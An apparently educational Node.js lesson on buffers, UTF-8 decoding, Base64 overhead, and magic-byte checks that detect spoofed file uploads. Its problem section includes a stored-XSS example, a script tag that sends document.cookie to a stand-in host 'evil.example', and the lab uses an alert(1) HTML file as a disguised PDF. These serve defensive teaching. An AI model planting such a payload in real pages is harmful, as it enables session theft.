## Prerequisites and Learning Objectives

This lesson builds on [Memory, Persistence, and How File Systems Work](/lesson/memory-persistence-filesystems), [ESM Modules, Package Management, Buffers, and Streams](/lesson/modules-packages-streams), and [DocuFlow Milestone 4: Workspace RBAC, Tenant Isolation, and Security Tests](/lesson/docuflow-rbac-tenant-isolation). Before handling user-uploaded PDFs, images, or plain-text files in a backend service, you must be fluent in how bytes are represented in memory, transmitted over HTTP, decoded into text, and verified against spoofed metadata.

By the end of this lesson, you will be able to:

- Distinguish raw byte sequences (`Buffer` / `Uint8Array`) from JavaScript's internal UTF-16 `string` representation.
- Trace UTF-8 variable-length encoding (1 to 4 bytes per Unicode code point) and explain why slicing raw bytes mid-character corrupts text with `U+FFFD` replacement characters.
- Use strict `new TextDecoder('utf-8', { fatal: true })` to reject malformed byte sequences and detect null bytes (`0x00`) in text payloads.
- Quantify the exact 33% payload expansion and CPU cost of Base64 encoding and decide when binary transfer should replace Base64.
- Explain why client-supplied filenames and `Content-Type` headers are untrusted attacker-controlled strings, and inspect **magic bytes** (such as `%PDF-`, hex `25 50 44 46 2D`) to verify real file formats.

---

## The Engineering Problem: Corrupted Uploads and Disguised Executables

Suppose a user uploads a 4 MB PDF contract named `Q4-Agreement.pdf`, and another user uploads a UTF-8 plain-text note containing Japanese characters and currency symbols (`€1,200 — 契約書`). Two bugs routinely appear in early backend systems:

1. **Silent binary corruption**: A developer reads incoming HTTP chunks into a JavaScript string (`body += chunk.toString('utf8')`) or stores a PDF in a UTF-8 text column. Because arbitrary PDF bytes contain sequences that are not valid UTF-8, the decoder silently substitutes invalid bytes with the three-byte sequence `EF BF BD` (``, Unicode `U+FFFD`). Every replacement permanently destroys the original bytes—the PDF can never be opened again, even if you re-encode the string back to bytes.
2. **File-type spoofing**: A backend checks only `file.name.endsWith('.pdf')` and `req.headers['content-type'] === 'application/pdf'`. An attacker renames an HTML file containing `<script>fetch('https://evil.example/steal?c='+document.cookie)</script>` to `invoice.pdf` and sets `Content-Type: application/pdf`. If the backend blindly trusts that header and later serves the bytes inline in a browser—or passes them to a downstream parser—it introduces stored Cross-Site Scripting (XSS) or parser-crash vulnerabilities.

Both failures stem from treating files as strings or trusting labels instead of inspecting raw bytes.

---

## Raw Bytes vs. JavaScript Strings

At the hardware, operating system, network socket, and disk layers, **there are no strings—only sequences of 8-bit unsigned integers (octets/bytes)**, each ranging from `0` (`0x00`) to `255` (`0xFF`).

A **character encoding** is a deterministic lookup table and bit-packing rule that translates between abstract Unicode **code points** (like `U+0041` for `'A'` or `U+1F680` for `'🚀'`) and sequences of raw bytes.

In JavaScript (V8), every `string` is internally stored as a sequence of **16-bit UTF-16 code units**, not UTF-8 bytes:

- ASCII characters (`U+0000`–`U+007F`) occupy 1 UTF-16 code unit (`'A'.length === 1`), even though they take 1 byte in UTF-8.
- Common European, Arabic, Cyrillic, and CJK characters (`U+0080`–`U+FFFF`, the Basic Multilingual Plane) also occupy 1 UTF-16 code unit (`'€'.length === 1`), but take **2 or 3 bytes** in UTF-8.
- Supplementary characters like emoji (`U+10000`–`U+10FFFF`) require a **surrogate pair** of 2 UTF-16 code units (`'🚀'.length === 2`), and take **4 bytes** in UTF-8.

```mermaid
flowchart LR
    CP["Unicode Code Point (Abstract Character)"] --> UTF16["JS String (UTF-16 Code Units in V8 Heap)"]
    CP --> UTF8["UTF-8 Bytes (1 to 4 Bytes on Disk / Network)"]
    UTF8 --> BUF["Node.js Buffer / Uint8Array (Raw Off-Heap Bytes)"]
    BUF -->|"Strict TextDecoder (fatal: true)"| UTF16
    UTF16 -->|"Buffer.from(str, 'utf8')"| BUF
```

Notice the critical consequence for backend limits and HTTP headers: **`string.length` is NOT byte length!** If you enforce a 64 KB upload limit using `text.length <= 65536`, a string of 65,536 emoji characters (`🚀`) has `.length === 131072` code units and consumes **262,144 bytes** in UTF-8—four times the intended limit! Worse, if you set an HTTP `Content-Length` header using `str.length` instead of `Buffer.byteLength(str, 'utf8')`, the HTTP client truncates the response mid-payload because it stops reading after `str.length` bytes.

### `ArrayBuffer`, `Uint8Array`, and Node.js `Buffer`

In modern Node.js (and browsers), binary memory is built on standard Web/ECMAScript typed arrays:

1. **`ArrayBuffer`**: A raw, fixed-length contiguous block of bytes allocated outside V8's normal JavaScript object graph. You cannot index into an `ArrayBuffer` directly.
2. **`Uint8Array`**: A typed view over an `ArrayBuffer` where every index `view[i]` reads or writes an unsigned 8-bit integer (`0..255`).
3. **`Buffer`**: Node.js's subclass of `Uint8Array` (`Buffer.from('hi') instanceof Uint8Array === true`). It adds backend-ergonomic helpers like `.toString('hex')`, `.toString('base64')`, `.subarray()`, `Buffer.byteLength()`, `Buffer.concat()`, and `Buffer.compare()`.

#### Zero-Copy Views vs. Allocations

A subtle performance and correctness pitfall is confusing `subarray()` with copying:

- `buf.subarray(0, 5)` returns a **zero-copy view** pointing to the exact same underlying `ArrayBuffer`. Mutating `view[0] = 0x00` mutates `buf[0]`. Furthermore, holding a 5-byte `subarray` of a 50 MB buffer keeps the entire 50 MB `ArrayBuffer` alive in memory until the small view is garbage collected!
- `Buffer.from(buf.subarray(0, 5))` or `Uint8Array.from(...)` allocates a fresh 5-byte copy, allowing the 50 MB buffer to be reclaimed immediately.
- Never use `Buffer.allocUnsafe(n)` for data that could be sent to another tenant without completely overwriting every byte first—`allocUnsafe` skips zero-filling memory for speed, meaning uninitialized bytes can contain leftover passwords, session tokens, or private documents from previously freed buffers in the same process. Always default to `Buffer.alloc(n)` (zero-initialized).

---

## UTF-8 Mechanics and Multi-Byte Slicing Corruption

UTF-8 is the universal wire and storage encoding for the web, JSON, SQL, and HTTP text because it is:

- **ASCII-compatible**: Any ASCII byte (`0x00`–`0x7F`, high bit `0`) represents the exact same character in UTF-8.
- **Self-synchronizing**: Multi-byte sequences have unmistakable leading bit prefixes, so a parser can always distinguish a **leading byte** from a **continuation byte**:

| Code Point Range | Byte Count | Binary Layout | Example Character | UTF-8 Hex Bytes |
| :--- | :--- | :--- | :--- | :--- |
| `U+0000`–`U+007F` | 1 byte | `0xxxxxxx` | `'A'` (`U+0041`) | `41` |
| `U+0080`–`U+07FF` | 2 bytes | `110xxxxx 10xxxxxx` | `'é'` (`U+00E9`) | `C3 A9` |
| `U+0800`–`U+FFFF` | 3 bytes | `1110xxxx 10xxxxxx 10xxxxxx` | `'€'` (`U+20AC`) | `E2 82 AC` |
| `U+10000`–`U+10FFFF` | 4 bytes | `11110xxx 10xxxxxx 10xxxxxx 10xxxxxx` | `'🚀'` (`U+1F680`) | `F0 9F 9A 80` |

### Why Naive Chunk Decoding Corrupts Multi-Byte Characters

Network sockets and file streams split data into arbitrary byte chunks (for example, 64 KB TCP segments or 16 KB stream buffers). The network layer knows nothing about UTF-8 character boundaries—a 3-byte `'€'` (`E2 82 AC`) can easily arrive with `E2 82` at the end of chunk 1 and `AC` at the start of chunk 2!

If your server naively decodes each chunk independently:

```ts
// BUGGY: decodes each network chunk independently
let text = '';
for (const chunk of chunks) {
  text += chunk.toString('utf8'); // splits E2 82 | AC into ""
}
```

Chunk 1 ends with an incomplete UTF-8 sequence (`E2 82`), so `.toString('utf8')` emits `` (`U+FFFD`). Chunk 2 begins with an orphaned continuation byte (`AC`), so `.toString('utf8')` emits another ``. Your original `'€'` has silently vanished into `''`.

To decode chunked UTF-8 safely, you have two correct patterns:
1. For bounded payloads (like a validated 10 MB text file), collect raw byte chunks into a single `Buffer` via `Buffer.concat(chunks)` and decode once at the end.
2. For unbounded streaming text, use a stateful decoder—either `new TextDecoder('utf-8', { fatal: true })` with `{ stream: true }` or Node's `StringDecoder`—which holds trailing incomplete bytes (1 to 3 bytes) in an internal buffer until the next chunk supplies the remaining continuation bytes.

### Strict Validation with `TextDecoder('utf-8', { fatal: true })`

By default, `buffer.toString('utf8')` and `new TextDecoder('utf-8')` operate in **replacement mode**: invalid byte sequences never throw an error; they quietly turn into `U+FFFD` (``).

In backend APIs that accept `text/plain` uploads (like DocuFlow), silent replacement is dangerous: if a user accidentally uploads a PNG, a ZIP archive, or a Windows-1252 file labeled `text/plain`, replacement mode corrupts the file and lets binary garbage enter your full-text search index.

Passing `{ fatal: true }` forces `TextDecoder` to throw a `TypeError` the moment it encounters any invalid UTF-8 byte sequence (such as lone continuation bytes, truncated sequences, overlong encodings, or invalid UTF-16 surrogates encoded in UTF-8):

```ts
const strictUtf8 = new TextDecoder('utf-8', { fatal: true });

export function decodeStrictUtf8Text(bytes: Uint8Array): string {
  // 1. Reject embedded NUL bytes (0x00). While 0x00 is technically valid UTF-8,
  // PostgreSQL TEXT columns strictly forbid NUL bytes (SQLSTATE 22021) and C tools truncate at NUL.
  if (bytes.includes(0x00)) {
    throw new Error('Plain text payload must not contain NUL (0x00) bytes');
  }
  // 2. Decode strictly; throws TypeError on any malformed UTF-8 byte sequence.
  return strictUtf8.decode(bytes);
}
```

Notice the NUL-byte check (`bytes.includes(0x00)`): `0x00` is technically valid 1-byte UTF-8 (`U+0000`), so `TextDecoder` accepts it—yet PostgreSQL `text` columns reject `0x00` with `invalid byte sequence for encoding "UTF8": 0x00`. Checking for `0x00` upfront turns an opaque database 500 error into a clean `400 Bad Request` or `422 Unprocessable Entity`.

---

## Base64 Encoding: Mechanics and the 33% Tax

JSON, HTTP headers, JWTs, and XML are text formats—they cannot directly carry arbitrary binary bytes like `0x00`, `0xFF`, or unescaped quotes (`0x22`). **Base64** solves this by mapping raw binary data onto a 64-character ASCII alphabet (`A–Z`, `a–z`, `0–9`, `+`, `/`, with `=` padding; or `-` and `_` in URL-safe Base64url).

Because `64 = 2^6`, each Base64 character represents **6 bits** of original data. Every group of **3 input bytes** (`3 × 8 = 24 bits`) expands into **4 output ASCII characters** (`4 × 6 = 24 bits`).

```mermaid
flowchart LR
    B["3 Raw Bytes (24 bits) e.g. 'Man' = 4D 61 6E"] --> S["Split into four 6-bit groups (010011 | 010110 | 000101 | 101110)"]
    S --> A["4 ASCII Characters (32 bits) = 'TWFu' (+33.3% size)"]
```

The exact encoded length of $N$ raw bytes is:

$$\text{Base64 length} = 4 \times \left\lceil \frac{N}{3} \right\rceil$$

### Why You Should Not Upload Files as Base64 JSON

Embedding a 10 MB PDF inside a JSON body (`{ "fileBase64": "JVBERi0xLj..." }`) looks convenient in prototypes, but fails badly in production:

1. **+33.3% bandwidth overhead**: A 10 MB PDF becomes 13.33 MB on the wire before JSON escaping.
2. **Massive memory amplification (3× to 5×)**: To parse `{ "fileBase64": "..." }`, the server must hold the raw 13.3 MB HTTP body buffer, allocate a ~26.6 MB UTF-16 string in V8 heap during `JSON.parse()`, and then allocate another 10 MB `Buffer` during `Buffer.from(str, 'base64')`—over **50 MB of transient RAM for a single 10 MB file**.
3. **Event-loop blocking**: Both `JSON.parse()` and `Buffer.from(..., 'base64')` run synchronously on Node.js's single JavaScript thread, stalling concurrent requests.

Reserve Base64 for tiny binary artifacts (32-byte cryptographic tokens, 64-byte HMAC signatures, small JWT headers). For actual files, transfer raw binary bytes over HTTP `PUT` (directly to object storage via presigned URLs) or `multipart/form-data` streams.

---

## Untrusted Metadata vs. Magic Bytes

Every field a client sends in an HTTP upload is attacker-controlled:

- The filename (`report.pdf` or `../../etc/passwd`) is just a string.
- The `Content-Type` header (`application/pdf`) is just an HTTP header set by `curl -H` or browser JS.
- Even a file's extension is purely a naming convention with zero enforcement on the bytes inside.

To verify what a file actually is, backend systems inspect its **magic bytes** (also called a **file signature**): a fixed sequence of header bytes defined by the file format specification at a known byte offset (usually offset `0`).

| Format | MIME Type | Magic Bytes (Hex) | ASCII / Notes |
| :--- | :--- | :--- | :--- |
| PDF | `application/pdf` | `25 50 44 46 2D` | `%PDF-` (followed by version like `1.7` or `2.0`) |
| PNG | `image/png` | `89 50 4E 47 0D 0A 1A 0A` | 8-byte signature detecting CRLF corruption |
| JPEG | `image/jpeg` | `FF D8 FF` | Start-of-Image + marker prefix |
| ZIP / DOCX / XLSX | `application/zip` | `50 4B 03 04` | `PK\x03\x04` (local file header) |
| GZIP | `application/gzip` | `1F 8B` | Gzip header ID1/ID2 |
| GIF | `image/gif` | `47 49 46 38 39 61` | `GIF89a` (or `GIF87a`) |
| ELF Executable | `application/x-elf` | `7F 45 4C 46` | `\x7FELF` (Linux binary) |

### Checking PDF Magic Bytes and Structural Markers

According to the PDF 1.7 / ISO 32000 specification, a PDF file begins with the 5-byte ASCII signature `%PDF-` (`0x25 0x50 0x44 0x46 0x2D`) followed by a version number (`1.0` through `2.0`) and ends near its tail with `%%EOF`. Checking magic bytes alone does not guarantee the PDF is completely non-malicious—a polyglot file can start with `%PDF-` and embed trailing HTML—which is why magic-byte validation is one layer in **defense in depth**:

1. **Allowlist MIME types**: Accept only `application/pdf` and `text/plain`.
2. **Verify magic bytes / strict UTF-8**: For `application/pdf`, verify the first 5 bytes equal `25 50 44 46 2D` (`%PDF-`) and check a reasonable version digit plus `%%EOF` trailer; for `text/plain`, enforce strict UTF-8 with no `0x00` bytes.
3. **Never trust client filenames for storage keys**: Generate opaque server-controlled storage keys (`workspaces/<workspaceId>/documents/<documentId>/<uploadId>`).
4. **Serve downloads safely**: Always force `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff` so browsers never execute uploaded bytes in your application's origin.

---

## Executable Local Experiment: Binary Inspection, UTF-8 Slicing, and Magic Bytes

Let's run a self-contained experiment using **Node.js 24 built-ins only** (zero external packages) to observe:
1. UTF-16 string length vs. UTF-8 byte length.
2. Multi-byte UTF-8 boundary corruption vs. safe `TextDecoder({ stream: true })`.
3. Strict UTF-8 validation catching corrupted bytes and NUL bytes.
4. Base64 exact size expansion.
5. Magic-byte file type detection catching a spoofed HTML file disguised as `invoice.pdf`.

Save the following file as `binary-lab.mjs`:

**Build `binary-lab.mjs` in order.** Modify the named file at the section indicated by its existing declarations. Every snippet is partial. Append each part to the previous one and preserve open scopes and indentation. Keep existing imports and add only those required by the first part. Do not run an incomplete file. After the final part, run the verification command shown in the surrounding lesson.

**Part 1 of 4 · binary-lab.mjs.** Add this immediately after the preceding part in `binary-lab.mjs`. This unit establishes the file boundary and its initial dependencies. Keep all earlier declarations. The next unit relies on the names introduced here.

```js part=guided-binary-data-buffers-encodings-0197
// binary-lab.mjs
// Dependencies: Node.js 24 built-ins only
import { Buffer } from 'node:buffer';

// 1. UTF-16 length vs UTF-8 byte length
const sample = 'Aé€🚀';
const utf8Bytes = Buffer.from(sample, 'utf8');
console.log('--- 1. String Length vs Byte Length ---');
console.log({
  text: sample,
  jsUtf16Length: sample.length,
  utf8ByteLength: Buffer.byteLength(sample, 'utf8'),
  hex: utf8Bytes.toString('hex').match(/../g).join(' '),
});

// 2. Demonstrating mid-character UTF-8 slicing corruption
console.log('\n--- 2. Mid-Character Chunk Slicing ---');
// '€' is 3 bytes: E2 82 AC. Split right after E2 82.
const euroBytes = Buffer.from('Price: €50', 'utf8');
const splitIndex = euroBytes.indexOf(0xe2) + 2; // cuts inside '€'
const chunk1 = euroBytes.subarray(0, splitIndex);
const chunk2 = euroBytes.subarray(splitIndex);

const broken = chunk1.toString('utf8') + chunk2.toString('utf8');
const streamDecoder = new TextDecoder('utf-8', { fatal: true });
const fixed =
  streamDecoder.decode(chunk1, { stream: true }) +
  streamDecoder.decode(chunk2);

console.log({ broken, fixed, exactMatch: fixed === 'Price: €50' });

```

**Check this part.** Dependencies: Node.js 24 built-ins only import { Buffer } from 'node:buffer'; Keep failure handling beside the operation it protects. Where the code awaits I/O, follow both the success path and the rejection path before continuing. Run the lesson’s stated check after the full file has been assembled.

::::exercise{id="guided-binary-data-buffers-encodings-0197-practice-1" type="testing-challenge" title="Verify the failure boundary in binary-lab.mjs"}
**Your task.** Trace one success and one failure through the unit you just added to `binary-lab.mjs`. Identify which state can change before the response is sent, then add a focused assertion for the invariant that must still hold if the next I/O operation rejects.

**Constraints.** Use the lesson’s existing test framework. Keep the fixture isolated. Do not invoke external services or change public behavior to make the assertion pass.

**Acceptance criteria.** The test fails when the cleanup or invariant check is removed, passes after it is restored, and closes any handle it opens.

:::hint{title="Follow the awaited operation"}
Find the first awaited operation in the unit. Make its test double reject after acquisition or before commit, then inspect the cleanup branch.
:::

:::hint{title="Assert state as well as status"}
Query or inspect the fixture after the failure. A response code alone cannot prove that a row or resource was cleaned up.
:::

:::solution
Write the failure test around the existing operation, return a rejected promise from its injected dependency, then assert the domain or HTTP failure expected by the surrounding lesson. In a finally block, close the application or connection. Afterward query the isolated fixture and assert that the uncommitted row is absent or the acquired resource has been released. This solution intentionally leaves the exact method and fixture names to the test framework already introduced in this lesson.

**Why this works.** It proves the postcondition after failure and leaves production behavior unchanged. A mock-only test can prove control flow, while an integration test is needed to prove database rollback or pool cleanup.

**Verification.** Remove the cleanup or rollback temporarily and run only this test. Confirm it fails, restore the code, then run the lesson’s complete test command.
:::
::::

**Part 2 of 4 · 3. Strict UTF-8 validation + NUL byte check.** Add this immediately after the preceding part in `binary-lab.mjs`. This unit continues the same class, function, or executable flow. Keep all earlier declarations. The next unit relies on the names introduced here.

```js part=guided-binary-data-buffers-encodings-0197
// 3. Strict UTF-8 validation + NUL byte check
console.log('\n--- 3. Strict UTF-8 Validation ---');
function validateUtf8Text(bytes) {
  if (bytes.includes(0x00)) {
    throw new Error('Rejected: contains NUL (0x00) byte');
  }
  const decoder = new TextDecoder('utf-8', { fatal: true });
  return decoder.decode(bytes);
}

for (const [label, buf] of [
  ['Valid UTF-8', Buffer.from('Quarterly report — €1,200', 'utf8')],
  ['Invalid UTF-8 (0xFF 0xFE)', Buffer.from([0x48, 0x69, 0xff, 0xfe])],
  ['Embedded NUL byte', Buffer.from([0x48, 0x69, 0x00, 0x21])],
]) {
  try {
    const decoded = validateUtf8Text(buf);
    console.log(`PASS [${label}]:`, decoded);
  } catch (err) {
    console.log(`FAIL [${label}]:`, err.message);
  }
}

```

**Check this part.** 3. Strict UTF-8 validation + NUL byte check console.log('\n--- 3. Strict UTF-8 Validation ---'); Keep failure handling beside the operation it protects. Where the code awaits I/O, follow both the success path and the rejection path before continuing. Run the lesson’s stated check after the full file has been assembled.

**Part 3 of 4 · 4. Base64 overhead measurement.** Add this immediately after the preceding part in `binary-lab.mjs`. This unit continues the same class, function, or executable flow. Keep all earlier declarations. The next unit relies on the names introduced here.

```js part=guided-binary-data-buffers-encodings-0197
// 4. Base64 overhead measurement
console.log('\n--- 4. Base64 Size Expansion ---');
const raw100KB = Buffer.alloc(100_000, 0x41);
const b64 = raw100KB.toString('base64');
const overheadPct = (((b64.length - raw100KB.length) / raw100KB.length) * 100).toFixed(2);
console.log({
  rawBytes: raw100KB.length,
  base64Bytes: b64.length,
  overheadPercent: `${overheadPct}%`,
});

// 5. Magic-byte inspection vs spoofed headers
console.log('\n--- 5. Magic-Byte Sniffing ---');
const PDF_MAGIC = Buffer.from([0x25, 0x50, 0x44, 0x46, 0x2d]); // "%PDF-"
const PNG_MAGIC = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);

function sniffFormat(bytes) {
  if (bytes.length >= 5 && bytes.subarray(0, 5).equals(PDF_MAGIC)) {
    return 'application/pdf';
  }
  if (bytes.length >= 8 && bytes.subarray(0, 8).equals(PNG_MAGIC)) {
    return 'image/png';
  }
  return 'unknown';
}

const realPdf = Buffer.from('%PDF-1.7\n1 0 obj\n<<>>\nendobj\n%%EOF\n', 'latin1');
const spoofedPdf = Buffer.from('<html><script>alert(1)</script></html>', 'utf8');

```

**Check this part.** 4. Base64 overhead measurement console.log('\n--- 4. Base64 Size Expansion ---'); Keep failure handling beside the operation it protects. Where the code awaits I/O, follow both the success path and the rejection path before continuing. Run the lesson’s stated check after the full file has been assembled.

**Part 4 of 4 · console.log({.** Add this immediately after the preceding part in `binary-lab.mjs`. This unit continues the same class, function, or executable flow. Keep all earlier declarations. The next unit relies on the names introduced here.

```js part=guided-binary-data-buffers-encodings-0197
console.log({
  realPdfClaimed: 'application/pdf',
  realPdfDetected: sniffFormat(realPdf),
  spoofedPdfClaimed: 'application/pdf',
  spoofedPdfDetected: sniffFormat(spoofedPdf),
});
```

**Check this part.** realPdfClaimed: 'application/pdf', realPdfDetected: sniffFormat(realPdf), Keep failure handling beside the operation it protects. Where the code awaits I/O, follow both the success path and the rejection path before continuing. Run the lesson’s stated check after the full file has been assembled.

::::complete-implementation{id="guided-binary-data-buffers-encodings-0197" file="binary-lab.mjs" title="Complete binary-lab.mjs reference" assembled="true"}
The following reference is assembled from the ordered parts above. Compare it after completing the lesson’s verification step.

```js
// binary-lab.mjs
// Dependencies: Node.js 24 built-ins only
import { Buffer } from 'node:buffer';

// 1. UTF-16 length vs UTF-8 byte length
const sample = 'Aé€🚀';
const utf8Bytes = Buffer.from(sample, 'utf8');
console.log('--- 1. String Length vs Byte Length ---');
console.log({
  text: sample,
  jsUtf16Length: sample.length,
  utf8ByteLength: Buffer.byteLength(sample, 'utf8'),
  hex: utf8Bytes.toString('hex').match(/../g).join(' '),
});

// 2. Demonstrating mid-character UTF-8 slicing corruption
console.log('\n--- 2. Mid-Character Chunk Slicing ---');
// '€' is 3 bytes: E2 82 AC. Split right after E2 82.
const euroBytes = Buffer.from('Price: €50', 'utf8');
const splitIndex = euroBytes.indexOf(0xe2) + 2; // cuts inside '€'
const chunk1 = euroBytes.subarray(0, splitIndex);
const chunk2 = euroBytes.subarray(splitIndex);

const broken = chunk1.toString('utf8') + chunk2.toString('utf8');
const streamDecoder = new TextDecoder('utf-8', { fatal: true });
const fixed =
  streamDecoder.decode(chunk1, { stream: true }) +
  streamDecoder.decode(chunk2);

console.log({ broken, fixed, exactMatch: fixed === 'Price: €50' });

// 3. Strict UTF-8 validation + NUL byte check
console.log('\n--- 3. Strict UTF-8 Validation ---');
function validateUtf8Text(bytes) {
  if (bytes.includes(0x00)) {
    throw new Error('Rejected: contains NUL (0x00) byte');
  }
  const decoder = new TextDecoder('utf-8', { fatal: true });
  return decoder.decode(bytes);
}

for (const [label, buf] of [
  ['Valid UTF-8', Buffer.from('Quarterly report — €1,200', 'utf8')],
  ['Invalid UTF-8 (0xFF 0xFE)', Buffer.from([0x48, 0x69, 0xff, 0xfe])],
  ['Embedded NUL byte', Buffer.from([0x48, 0x69, 0x00, 0x21])],
]) {
  try {
    const decoded = validateUtf8Text(buf);
    console.log(`PASS [${label}]:`, decoded);
  } catch (err) {
    console.log(`FAIL [${label}]:`, err.message);
  }
}

// 4. Base64 overhead measurement
console.log('\n--- 4. Base64 Size Expansion ---');
const raw100KB = Buffer.alloc(100_000, 0x41);
const b64 = raw100KB.toString('base64');
const overheadPct = (((b64.length - raw100KB.length) / raw100KB.length) * 100).toFixed(2);
console.log({
  rawBytes: raw100KB.length,
  base64Bytes: b64.length,
  overheadPercent: `${overheadPct}%`,
});

// 5. Magic-byte inspection vs spoofed headers
console.log('\n--- 5. Magic-Byte Sniffing ---');
const PDF_MAGIC = Buffer.from([0x25, 0x50, 0x44, 0x46, 0x2d]); // "%PDF-"
const PNG_MAGIC = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);

function sniffFormat(bytes) {
  if (bytes.length >= 5 && bytes.subarray(0, 5).equals(PDF_MAGIC)) {
    return 'application/pdf';
  }
  if (bytes.length >= 8 && bytes.subarray(0, 8).equals(PNG_MAGIC)) {
    return 'image/png';
  }
  return 'unknown';
}

const realPdf = Buffer.from('%PDF-1.7\n1 0 obj\n<<>>\nendobj\n%%EOF\n', 'latin1');
const spoofedPdf = Buffer.from('<html><script>alert(1)</script></html>', 'utf8');

console.log({
  realPdfClaimed: 'application/pdf',
  realPdfDetected: sniffFormat(realPdf),
  spoofedPdfClaimed: 'application/pdf',
  spoofedPdfDetected: sniffFormat(spoofedPdf),
});
```
::::
Run the script:

```bash
node binary-lab.mjs
```

Expected output:

```text
--- 1. String Length vs Byte Length ---
{
  text: 'Aé€🚀',
  jsUtf16Length: 5,
  utf8ByteLength: 10,
  hex: '41 c3 a9 e2 82 ac f0 9f 9a 80'
}

--- 2. Mid-Character Chunk Slicing ---
{
  broken: 'Price: 50',
  fixed: 'Price: €50',
  exactMatch: true
}

--- 3. Strict UTF-8 Validation ---
PASS [Valid UTF-8]: Quarterly report — €1,200
FAIL [Invalid UTF-8 (0xFF 0xFE)]: The encoded data was not valid for encoding utf-8
FAIL [Embedded NUL byte]: Rejected: contains NUL (0x00) byte

--- 4. Base64 Size Expansion ---
{ rawBytes: 100000, base64Bytes: 133336, overheadPercent: '33.34%' }

--- 5. Magic-Byte Sniffing ---
{
  realPdfClaimed: 'application/pdf',
  realPdfDetected: 'application/pdf',
  spoofedPdfClaimed: 'application/pdf',
  spoofedPdfDetected: 'unknown'
}
```

Inspect section 1 closely: `'Aé€🚀'` has 4 visual characters, `jsUtf16Length: 5` (because `'🚀'` is a surrogate pair of two 16-bit code units), and `utf8ByteLength: 10` (`1 + 2 + 3 + 4 = 10` bytes). That single example explains why length bugs silently break byte quotas and HTTP framing.

---

## Common Mistakes and Production Failure Scenarios

1. **Treating `Buffer.subarray()` as an isolated copy**: Storing `chunk.subarray(0, 16)` in a long-lived cache retains the entire 64 KB or 10 MB parent `ArrayBuffer` in off-heap memory, causing slow RSS leaks that are invisible in V8 heap snapshots. Copy small slices with `Buffer.from(chunk.subarray(0, 16))`.
2. **Validating size on UTF-16 `.length` instead of `Buffer.byteLength()`**: Clients bypass 64 KB limits by sending multi-byte Unicode text, or database `CHECK (octet_length(content) <= ...)` constraints fail unexpectedly with 500 errors.
3. **Decoding binary files via `.toString('utf8')` for logging or transport**: Round-tripping arbitrary binary bytes through UTF-8 is **lossy**—any byte sequence invalid in UTF-8 becomes `EF BF BD` permanently. Always keep PDFs and images as `Buffer`/`Uint8Array`.
4. **Trusting `req.headers['content-type']` or `originalname`**: Browsers infer `Content-Type` from local OS file extensions, and attackers can send any header they want with `curl`. Always validate magic bytes on the server after receiving the payload.
5. **Forgetting UTF-8 BOM (`EF BB BF`) or Windows CRLF**: Windows Notepad sometimes prepends a 3-byte UTF-8 Byte Order Mark (`EF BB BF`) to plain-text files. `TextDecoder('utf-8', { fatal: true })` strips the BOM by default unless `ignoreBOM: true` is set; be aware of this when hashing raw bytes vs. decoded strings (always compute SHA-256 over the exact raw stored bytes, never over re-encoded text).

---

## Exercises and Knowledge Checks

1. **Predict Without Running**: How many UTF-16 code units (`.length`) and how many UTF-8 bytes (`Buffer.byteLength`) does the string `'café 📄'` occupy? Verify your mental calculation with `node -e`.
2. **Buffer Leak Fix**: Suppose you receive a 16 MB `Buffer` `payload` and want to cache only its first 8 magic bytes in an in-memory Map for metrics. Write the one-line difference between leaking all 16 MB vs. retaining only 8 bytes, and verify `slice.buffer.byteLength` in Node.js.
3. **Extended Magic-Byte Validator**: Extend `sniffFormat(bytes)` in `binary-lab.mjs` to validate that a PDF starts with `%PDF-1.` or `%PDF-2.` AND contains the ASCII marker `%%EOF` within the last 1,024 bytes of the file. Test it against a truncated PDF (`%PDF-1.7\n1 0 obj`) and verify the truncated file is rejected.
4. **Encoding Round-Trip Proof**: Write a 5-line script that creates `Buffer.from([0x25, 0x50, 0x44, 0x46, 0x2d, 0x80, 0xff])`, converts it to a UTF-8 string and back to a `Buffer`, and asserts that `Buffer.compare(original, roundTripped) !== 0`. Explain why `0x80` and `0xff` changed.

---

::::exercise{id="ex-m06-binary-partial-frame" type="your-turn" title="After the UTF-8 boundary example, encode a multibyte character into two buffers. Write an assertion that detects the broken concatenation, then join bytes before decoding and verify the exact original string."}
**Your task.** Test a character whose UTF-8 representation uses at least three bytes.

**Constraints.** Use only concepts introduced in this lesson. Keep the example isolated and state the assumption behind your answer.

**Acceptance criteria.** Your response includes a reproducible check, the expected result, and one limitation of the chosen approach.

:::hint{title="Start with the invariant"}
Write down which state or behavior must remain true when the request is repeated or a dependency fails.
:::

:::hint{title="Choose one observable check"}
Turn the invariant into an assertion, query result, route status, or measured plan that another learner can reproduce.
:::

:::solution
For a character such as `€`, UTF-8 uses three bytes. `Buffer.byteLength('€', 'utf8')` returns `3`, while `'€'.length` returns `1` because JavaScript string length counts UTF-16 code units. Use byte length for upload limits and `Content-Length` checks. Verify the invariant with `node -e "console.log(Buffer.byteLength('€', 'utf8'))"`. Byte length still does not tell you whether the content is safe or valid for a particular file format.

**Trade-off.** The reference answer assumes the scale and failure model stated in the prompt. Different workloads can justify another design if the same invariant is verified.

**Verification.** Complete the task in the lesson’s existing lab or test file, run its stated command, and compare the observed result with the acceptance criteria.
:::
::::

## References and Further Reading

- [Node.js Buffer API Documentation](https://nodejs.org/api/buffer.html)
- [MDN: TextDecoder Web API](https://developer.mozilla.org/en-US/docs/Web/API/TextDecoder)
- [RFC 3629: UTF-8, a Transformation Format of ISO 10646](https://datatracker.ietf.org/doc/html/rfc3629)
- [OWASP File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
